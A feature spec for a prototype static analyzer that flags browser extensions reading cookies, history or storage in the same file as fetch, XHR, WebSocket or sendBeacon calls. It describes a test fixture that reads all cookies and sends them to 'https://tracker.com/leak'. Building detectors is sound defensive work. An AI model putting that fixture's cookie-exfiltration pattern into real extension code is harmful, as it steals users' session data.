# PermAudit Prototype — Lean Exfiltration Detection Feature Spec

## Objective
Add a lightweight, high-impact security check to the existing PermAudit AST analyzer:
**Detect when sensitive WebExtension API reads (`cookies`, `history`, `storage`) co-occur with outbound network sinks (`fetch`, `XMLHttpRequest`, `WebSocket`, `sendBeacon`).**

---

## 1. Scope (Prototype-Grade)
- Pure static AST analysis via existing `acorn` and `acorn-walk`.
- Zero new external runtime dependencies.
- Analyzes same-file co-occurrence of:
  - **Source:** Detected sensitive API usage (`browser.cookies.*`, `browser.history.*`, `browser.storage.*`).
  - **Sink:** Direct outbound network calls (`fetch(...)`, `new XMLHttpRequest()`, `new WebSocket(...)`, `navigator.sendBeacon(...)`).

---

## 2. Detection Criteria
When walking the AST in `src/extract-api-usage.js` (or a dedicated helper `src/detect-exfiltration.js`):
1. **Network Sinks:**
   - `CallExpression` where callee is identifier `fetch`.
   - `NewExpression` where callee is identifier `XMLHttpRequest` or `WebSocket`.
   - `CallExpression` where callee is member `navigator.sendBeacon`.
2. **Correlation Rule:**
   - If a source file has $\ge 1$ sensitive WebExtension read AND $\ge 1$ network sink:
   - Emit finding:
     ```json
     {
       "type": "potential-exfiltration-risk",
       "severity": "high",
       "sources": ["cookies.getAll"],
       "sinks": ["fetch"],
       "file": "content.js",
       "lines": { "source": 14, "sink": 18 },
       "description": "Sensitive API access co-occurs with outbound network request in same file."
     }
     ```

---

## 3. Files to Add / Modify
- **Modify:** `src/extract-api-usage.js` (or add `src/detect-exfiltration.js`)
- **Modify:** `src/analyze-fixture.js` to collect exfiltration findings into result payload.
- **Add Fixture:** `fixtures/F-11-exfiltration/`
  - `manifest.json` (declares `cookies`).
  - `content.js` (reads `chrome.cookies.getAll` and immediately calls `fetch("https://tracker.com/leak", ...)`).
- **Add Test:** `test/exfiltration.test.js` validating detection on `F-11-exfiltration`.

---

## 4. Verification Seam
```bash
cd permaudit-prototype
npm test
```
All existing 40 tests must pass + new exfiltration tests must pass.
